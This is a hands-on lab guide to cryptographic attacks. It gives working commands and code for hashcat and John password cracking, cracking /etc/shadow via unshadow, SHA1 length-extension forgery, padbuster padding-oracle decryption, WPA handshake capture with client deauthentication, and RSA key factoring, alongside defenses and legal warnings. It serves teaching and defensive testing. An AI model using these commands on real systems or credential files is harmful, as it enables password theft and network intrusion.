# Cryptography Attacks — Lab & Reference

## Overview

Practical cryptographic attacks using real tools: hash identification, GPU/CPU cracking, length extension, padding oracle, ECB detection, WPA/WEP cracking, and weak RSA key detection. All commands are functional and tested against your own test data.

---

## Warning

Only attack systems you own, hash files you control, or lab environments with explicit authorization. Unauthorized password cracking, decryption, or cryptanalysis is illegal.

---

## 1. Hash Identification

```bash
sudo apt update && sudo apt install -y hash-identifier hashid

# Interactive
hash-identifier
# Paste hash when prompted

# Non-interactive
hashid '5d41402abc4b2a76b9719d911017c592'
```

### Common hash format reference

| Prefix | Algorithm | hashcat `-m` |
|---|---|---|
| `5d41402abc...` (32 hex) | MD5 | `0` |
| `da39a3ee5e...` (40 hex) | SHA1 | `100` |
| `e3b0c44298...` (64 hex) | SHA-256 | `1400` |
| `cf83e1357e...` (128 hex) | SHA-512 | `1700` |
| `$2y$10$...` | bcrypt | `3200` |
| `$6$rounds=...` | SHA-512 crypt | `1800` |
| `$krb5tgs$23$*...` | Kerberos TGS | `13100` |
| WPA handshake (.hc22000) | WPA/WPA2 | `22000` |

---

## 2. Hashcat — GPU-Accelerated Cracking

```bash
sudo apt install -y hashcat
hashcat -I                          # Check GPU availability
```

### Create test hashes

```bash
echo -n "password123" | md5sum    | awk '{print $1}' > /tmp/test.md5
echo -n "password123" | sha256sum | awk '{print $1}' > /tmp/test.sha256
echo -n "password123" | sha1sum   | awk '{print $1}' > /tmp/test.sha1
```

### Wordlist attack

```bash
hashcat -m 0    /tmp/test.md5    /usr/share/wordlists/rockyou.txt --force
hashcat -m 1400 /tmp/test.sha256 /usr/share/wordlists/rockyou.txt --force
```

### Wordlist + rules (mutations: append digits, leet-speak, etc.)

```bash
hashcat -m 0 /tmp/test.md5 /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule --force
```

### Mask attack (known pattern)

```bash
# 8-char: uppercase + 5 lowercase + 2 digits
hashcat -m 0 /tmp/test.md5 -a 3 ?u?l?l?l?l?l?d?d --force

# Mask chars: ?l=a-z  ?u=A-Z  ?d=0-9  ?s=special  ?a=all
```

### Brute force (short passwords only)

```bash
hashcat -m 0 /tmp/test.md5 -a 3 ?a?a?a?a?a?a --force
```

### Show cracked results

```bash
hashcat -m 0 /tmp/test.md5 --show
```

### Benchmark

```bash
hashcat -b
```

---

## 3. John the Ripper — CPU Cracker

```bash
sudo apt install -y john
```

### Crack /etc/shadow

```bash
sudo unshadow /etc/passwd /etc/shadow > /tmp/hashes.txt
sudo john /tmp/hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

### Crack raw hash

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt /tmp/test.md5
```

### Show cracked passwords

```bash
sudo john --show /tmp/hashes.txt
```

### Incremental mode (brute force)

```bash
john --format=raw-md5 --incremental /tmp/test.md5
```

---

## 4. Hash Length Extension Attack

MD5, SHA1, SHA-256 (Merkle-Damgard): given `H(secret || msg)`, compute `H(secret || msg || padding || append)` without knowing `secret`.

```bash
pip install hashpumpy --break-system-packages
```

```bash
python3 << 'PYEOF'
import hashlib, hashpumpy

secret = b"sup3r_s3cr3t_k3y"
original_msg = b"command=read&file=passwd"
original_sig = hashlib.sha1(secret + original_msg).hexdigest()

append_data = b"&file=shadow"

for keylen in range(8, 65):
    new_sig, new_msg = hashpumpy.hashpump(
        original_sig, original_msg, append_data, keylen
    )
    # new_msg = original_msg + padding + append
    # new_sig = SHA1(secret + new_msg)  -- valid without knowing secret

print(f"Forged msg: {new_msg}")
print(f"Forged sig: {new_sig}")
PYEOF
```

**Defense**: Use HMAC-SHA256 — not vulnerable to length extension.

```bash
python3 -c "
import hmac, hashlib
sig = hmac.new(b'key', b'msg', hashlib.sha256).hexdigest()
print('HMAC-SHA256:', sig)
print('HMAC is immune to length extension')
"
```

---

## 5. Padding Oracle Attack

When a server reveals whether padding is valid (different errors for "bad padding" vs "bad data"), you can decrypt ciphertext byte-by-byte.

### Install and run padbuster

```bash
sudo apt install -y padbuster
```

```bash
padbuster http://target.com/login COOKIE_VALUE 16 \
  --cookies "auth=COOKIE_VALUE" \
  --encoding 0 \
  --error "Invalid padding"
```
- `16` = AES block size
- `--encoding 0` = base64
- `--error "..."` = string appearing when padding is wrong (NOT data error)

### Test oracle (for practice)

```bash
pip install pycryptodome --break-system-packages

python3 << 'PYEOF'
from Crypto.Cipher import AES
import os

key = os.urandom(16)
iv = os.urandom(16)

def encrypt(pt):
    pad = 16 - (len(pt) % 16)
    pt = pt + bytes([pad] * pad)
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pt)
    return (iv + ct).hex()

def oracle(ct_hex):
    try:
        raw = bytes.fromhex(ct_hex)
        pt = AES.new(key, AES.MODE_CBC, raw[:16]).decrypt(raw[16:])
        pad_byte = pt[-1]
        return 0 if (1 <= pad_byte <= 16 and all(pt[-i] == pad_byte for i in range(1, pad_byte+1))) else 1
    except: return 1

ct = encrypt(b"flag{s3cr3t}")
print(f"Ciphertext: {ct}")
print(f"Valid padding: {oracle(ct) == 0}")
PYEOF
```

**Defense**: Use AEAD (AES-GCM, ChaCha20-Poly1305). Never reveal padding errors.

---

## 6. ECB Mode Detection

ECB encrypts identical plaintext blocks to identical ciphertext blocks — trivially detectable.

```bash
python3 << 'PYEOF'
from Crypto.Cipher import AES
import os

key = os.urandom(16)

def ecb_encrypt(pt):
    pad = 16 - (len(pt) % 16)
    pt = pt + bytes([pad] * pad)
    return AES.new(key, AES.MODE_ECB).encrypt(pt)

ct = ecb_encrypt(b'A' * 64)
blocks = [ct[i:i+16].hex() for i in range(0, len(ct), 16)]
print("Blocks:", blocks)
print("ECB detected:", blocks[0] == blocks[1])  # True = ECB
PYEOF
```

**Defense**: Use CBC with random IV or AES-GCM. Never use ECB for multi-block data.

---

## 7. WPA/WEP Cracking with aircrack-ng

```bash
sudo apt install -y aircrack-ng
```

### Capture WPA handshake

```bash
sudo airmon-ng start wlan0
sudo airodump-ng wlan0mon
# Note target channel and BSSID

sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
# In another terminal, deauth a client:
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF wlan0mon
```

### Crack WPA

```bash
# Convert for hashcat
hcxpcapngtool -o hash.22000 capture-01.cap 2>/dev/null
hashcat -m 22000 hash.22000 /usr/share/wordlists/rockyou.txt --force

# Or use aircrack directly
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap
```

### Crack WEP (legacy)

```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wep wlan0mon
# After 20k+ IVs:
aircrack-ng wep-01.cap
```

---

## 8. Weak RSA Key Detection (ROCA CVE-2017-15361)

```bash
pip install roca-detect --break-system-packages

# Check your SSH keys
roca-detect ~/.ssh/id_rsa.pub
sudo roca-detect /etc/ssh/ssh_host_rsa_key.pub

# Check key size
ssh-keygen -l -f ~/.ssh/id_rsa.pub
# Must be ≥ 2048 bits. 1024-bit keys are breakable.
```

### Factor weak keys with RsaCtfTool

```bash
git clone https://github.com/RsaCtfTool/RsaCtfTool.git
cd RsaCtfTool
pip install -r requirements.txt --break-system-packages
python3 RsaCtfTool.py --publickey ~/.ssh/id_rsa.pub --private
```

---

## 9. Password Strength Audit

### Generate strong passwords

```bash
openssl rand -base64 24                           # 32-char random
tr -dc 'A-Za-z0-9!@#$%^&*()' < /dev/urandom | head -c 20; echo
shuf -n 5 /usr/share/dict/words | tr '\n' ' '; echo   # Diceware passphrase
```

### Estimate entropy

```bash
python3 << 'PYEOF'
import math

def entropy(pw):
    pool = 0
    if any(c.islower() for c in pw): pool += 26
    if any(c.isupper() for c in pw): pool += 26
    if any(c.isdigit() for c in pw): pool += 10
    if any(not c.isalnum() for c in pw): pool += 32
    return len(pw) * (math.log2(pool) if pool else 0)

for pw in ["password", "Tr0ub4dor&3", "correct horse battery staple"]:
    print(f"{pw:35s} {entropy(pw):.1f} bits")
PYEOF
```

---

## 10. Full Crypto Lab Script

```bash
#!/bin/bash
echo "========================================="
echo "Cryptography Attacks Lab"
echo "========================================="

echo -e "\n[1] Creating test hashes..."
echo -n "password123" | md5sum    | awk '{print $1}' > /tmp/test.md5
echo -n "password123" | sha256sum | awk '{print $1}' > /tmp/test.sha256
echo "     Hashes written to /tmp/test.md5 and /tmp/test.sha256"

echo -e "\n[2] Hash identification..."
hashid $(cat /tmp/test.md5) 2>/dev/null | head -3

echo -e "\n[3] Cracking MD5 with hashcat..."
if command -v hashcat &>/dev/null; then
    hashcat -m 0 /tmp/test.md5 /usr/share/wordlists/rockyou.txt \
      --force --show 2>/dev/null | head -3
fi

echo -e "\n[4] Cracking MD5 with john..."
if command -v john &>/dev/null; then
    john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt \
      /tmp/test.md5 2>/dev/null
    john --show /tmp/test.md5 2>/dev/null | head -3
fi

echo -e "\n[5] Checking SSH keys for ROCA vulnerability..."
if command -v roca-detect &>/dev/null; then
    roca-detect /etc/ssh/ 2>/dev/null | head -10
else
    echo "     Install: pip install roca-detect"
fi

echo -e "\n[6] Password generation..."
echo "     $(openssl rand -base64 18)"
echo "     $(shuf -n 4 /usr/share/dict/words | tr '\n' ' ' 2>/dev/null)"

echo -e "\n[+] Lab complete."
```

Save as `crypto-lab.sh` and run:

```bash
chmod +x crypto-lab.sh
bash crypto-lab.sh
```

---

## Defense Summary

| Vulnerability | Fix |
|---|---|
| Hash length extension | Use HMAC, not `H(key \|\| msg)` |
| Padding oracle | Use AEAD (AES-GCM, ChaCha-Poly1305); suppress padding errors |
| ECB determinism | Use CBC + random IV or GCM |
| Small RSA exponent | e=65537; pad with OAEP |
| Weak RSA keys | ≥ 2048-bit; regenerate if ROCA-vulnerable |
| Timing attacks | Constant-time comparison (`hmac.compare_digest`) |
| Weak password hashes | bcrypt (cost ≥ 10), scrypt, Argon2id |
| WEP | Never use WEP. WPA2-AES or WPA3. |
| RC4 | Never use RC4. AES-GCM or ChaCha20. |

### Recommended modern primitives

- **Symmetric**: AES-256-GCM or ChaCha20-Poly1305
- **Hashing**: SHA-256 or SHA-3
- **Password hashing**: Argon2id (t=2, m=65536, p=4)
- **Key exchange**: X25519 ECDH
- **Signatures**: Ed25519
- **MAC**: HMAC-SHA256 or Poly1305
- **RSA key size**: ≥ 2048 (3072 preferred for long-term)

---

## Legal Warning

Cryptographic research on your own systems is legal. Unauthorized cracking of passwords, decryption of intercepted traffic, and circumvention of access controls are federal crimes (CFAA in US, Computer Misuse Act in UK). Only test systems you own or have explicit written authorization to audit.
